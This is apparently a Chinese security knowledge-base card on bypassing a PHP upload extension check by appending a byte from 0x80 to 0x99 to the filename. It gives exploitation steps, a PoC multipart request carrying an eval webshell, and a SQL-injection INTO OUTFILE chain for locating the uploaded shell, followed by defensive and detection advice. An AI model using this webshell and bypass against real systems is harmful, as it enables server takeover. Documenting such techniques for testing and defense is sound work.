---
id: web-generic-file-upload-filename-trailing-byte-0x80-0x99-extension-bypass-json-encode-fail
title: 上传文件名尾部追加 \x80-\x99 单字节绕过 PHP 扩展名检查：xxxx.php\x81 成功落盘；文件名含非法 UTF-8 使 json_encode 失败、响应不回显文件地址
type: scenario
domain: web
path: web/generic/file-upload
technique: file-upload-filename-trailing-byte-extension-check-bypass-json-encode-fail
tags:
- file-upload
- php
- extension-bypass
- filename
- invalid-utf8
- json-encode
- webshell
- upload
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1522
  verified_at: '2026-12-22T10:16:36+08:00'
  notes: 已对照原文核对：ajaxUpload 用 move_uploaded_file 按原 pathname 落盘、文件名尾部追加 \x80-\x99 单字节（原文 {\x80-\x99}）绕过扩展名检查、json_encode 遇非法 UTF-8 失败不回显地址，均与原文一致；原文未给 getUpload 扩展名校验实现，卡片已注明；原文测试版本 8.2.6/9.1，未设 affected_versions；5 张外链图未下载，依据正文文字核对；产品名已匿名化。
url: /docs/web/generic/file-upload/web-generic-file-upload-filename-trailing-byte-0x80-0x99-extension-bypass-json-encode-fail/
draft: false
kb_aliases:
- xxxx.php\x81 上传
- 文件名尾字节绕过扩展名检查
- \x80-\x99 后缀绕过
- php 后缀追加高位字节
- json_encode 非法 UTF-8 失败
- 上传成功不回显路径
---

## 一句话结论

PHP 上传接口用文件名扩展名做校验时，把文件名改成 `xxxx.php\x81`（尾部追加 `\x80-\x99` 范围内任意单字节）即可绕过扩展名检查，让 PHP 内容以“非 .php 扩展名”落盘；但 `\x81` 是非法 UTF-8 字节，随后 `json_encode(array('error' => 0, 'url' => $url))` 会失败、响应里拿不到文件地址——原文随后用 SQL 注入导出 `file` 表来反查落盘文件名。

## 原理

- 原文上传点为 `module/file/control.php` 的 `ajaxUpload()`：`$file = $this->file->getUpload('imgFile');` 取到上传文件后直接 `move_uploaded_file($file['tmpname'], $this->file->savePath . $file['pathname'])` 落盘，再 `compressImage`、写 `TABLE_FILE`，最后 `die(json_encode(array('error' => 0, 'url' => $url)))` 返回 `$this->file->webPath . $file['pathname']`。
- **尾字节绕过**：抓包把上传文件名改成 `xxxx.php\x81`（原文：`*` 可以是 `{\x80-\x99}` 中任意一字节）。这样扩展名不再是 `.php`（扩展名比较/黑名单匹配不上），PHP 内容成功写入上传目录。原文未贴出 `getUpload()` 内扩展名校验的实现，只说这样“可以成功上传一个 shell”。
- **为什么响应不返回地址**：落盘文件名 `$file['pathname']` 带 `\x81` 这种非法 UTF-8 字节，`json_encode()` 遇到非法 UTF-8 会失败（PHP 5.x 返回 `false`、输出为空）。原文的描述是 `die(json_encode(...))` “会错误而不会返回文件的地址”。于是“上传成功”与“知道文件在哪”脱节。
- 由于拿不到 URL，原文的完整链是：后台上传 `xxxx.php\x81` → 用 `product-updateorder` 的 `orderBy` 堆叠 SQL 注入执行 `SELECT * FROM file INTO OUTFILE 'd:/2'` 把 `file` 表（记录 `pathname`）导出 → 读导出文件得到文件名 → 访问 webshell。
- 适用面：任何“校验扩展名 → 用原文件名（或含原始文件名派生的名字）落盘 → 把路径放 JSON 回显”的 PHP 上传接口都可能出现这类现象；原文实测 8.2.6 成功、9.1 不行（原文未展开服务器如何解析 `xxxx.php\x81` 这个文件名，只说上传后可作 shell 使用）。

## 触发条件

- 目标上传接口对文件名的扩展名做黑名单/白名单校验（而不是内容校验），且落盘文件名保留原名或由原名派生（`$file['pathname']` 来自上传文件名）。
- 校验遇到尾部追加的 `\x80-\x99` 字节时判定为“非危险扩展名”（原文实测 8.2.6 可绕过，9.1 不行）。
- 需要有一个可上传文件的后台账号（原文条件之一“至少有一个可以上传文件的后台账号”）。
- 响应通过 `json_encode` 输出且未处理非法 UTF-8 —— 路径回显会失败，需要另行获取落盘文件名（如注入导出 file 表）。

## 利用步骤

1. 登录后台，进入带 `ajaxUpload` 的上传功能（字段名 `imgFile`）。
2. 用 Burp 抓包，把上传文件名改为 `xxxx.php\x81`（`\x81` 可换 `\x80-\x99` 任一字节），文件内容为 PHP 代码，发送。
3. 服务端 `move_uploaded_file` 成功、`file` 表插入一条记录；但 `json_encode(array('error' => 0, 'url' => ...))` 因非法 UTF-8 失败，响应无 URL。
4. 通过其它途径获取落盘文件名（原文用 `orderBy` 堆叠注入 `SELECT * FROM file INTO OUTFILE ...` 导出 `file` 表，见关联卡）。
5. 按 `webPath . pathname` 访问该文件，验证 PHP 执行。

## PoC

上传请求（示意）：

```http
POST /<app>/file-ajaxUpload HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="imgFile"; filename="xxxx.php\x81"
Content-Type: image/jpeg

<?php eval($_POST['x']); ?>
------x--
```

（`\x81` 为原始单字节 0x81，不是字符串 `\x81`。）

落盘与回显逻辑（原文 `ajaxUpload` 片段）：

```php
$file = $this->file->getUpload('imgFile');
$file = $file[0];
if($file)
{
    if($file['size'] == 0) die(json_encode(array('error' => 1, 'message' => $this->lang->file->errorFileUpload)));
    if(@move_uploaded_file($file['tmpname'], $this->file->savePath . $file['pathname']))
    {
        $file = $this->file->compressImage($file);
        ...
        $this->dao->insert(TABLE_FILE)->data($file)->exec();
        $url = $this->file->webPath . $file['pathname'];
        die(json_encode(array('error' => 0, 'url' => $url)));
    }
}
```

## 变体与关联

- 同文主链：[[web-generic-sqli-product-updateorder-orderby-stacked-outfile-file-table-shell-locate]]（用 `orderBy` 堆叠注入 `INTO OUTFILE` 导出 `file` 表反查本上传的文件名）。
- 同族上传绕过：[[web-generic-file-upload-php-array-end-count-order-bypass]]（数组键错位绕过扩展名白名单）、[[web-generic-file-upload-upload-allow-param-whitelist-bypass]]（allow 参数当扩展名白名单）、[[web-generic-file-upload-htaccess-dotfile-chmod-glob-php-exec]]（.htaccess 让 .txt 解析 PHP）。
- 变体：尾部追加字节不限于 `\x80-\x99`，任何让扩展名匹配失败、又能落盘并在访问时仍被解析为 PHP 的字符（尾点、尾空格、`::$DATA`、分号、`%00`（旧 PHP）等）都属同族思路，取决于校验实现与 Web 服务器解析规则。
- 变体：若响应不被 `json_encode` 破坏（如纯文本输出），上传后可直接拿到 URL；本卡的特殊点是“上传成功但地址不可见”，必须配合信息泄露/注入取文件名。
- 边界：扩展名白名单在规范化后比较（如 `pathinfo` + 去除非法字符）、落盘重命名为随机名、上传目录禁止执行、`json_encode` 使用 `JSON_INVALID_UTF8_SUBSTITUTE` 回显路径时，本手法效果下降。

## 检测与防御

- 防御：上传校验用白名单 + 内容检测（`finfo`/`getimagesize`），对文件名做规范化（拒绝非 UTF-8、控制字符与多余扩展名）；落盘时强制重命名为安全扩展名；上传目录禁止 PHP 解析（`php_admin_flag engine off`、`RemoveHandler`）。
- 防御：响应输出使用 `JSON_INVALID_UTF8_SUBSTITUTE` 等选项，避免因非法文件名导致 `json_encode` 失败（也便于发现异常）。
- 检测：上传文件名含非 ASCII 高位字节或非法 UTF-8；上传后 `file` 表出现非图片扩展名记录；上传目录出现可执行脚本。
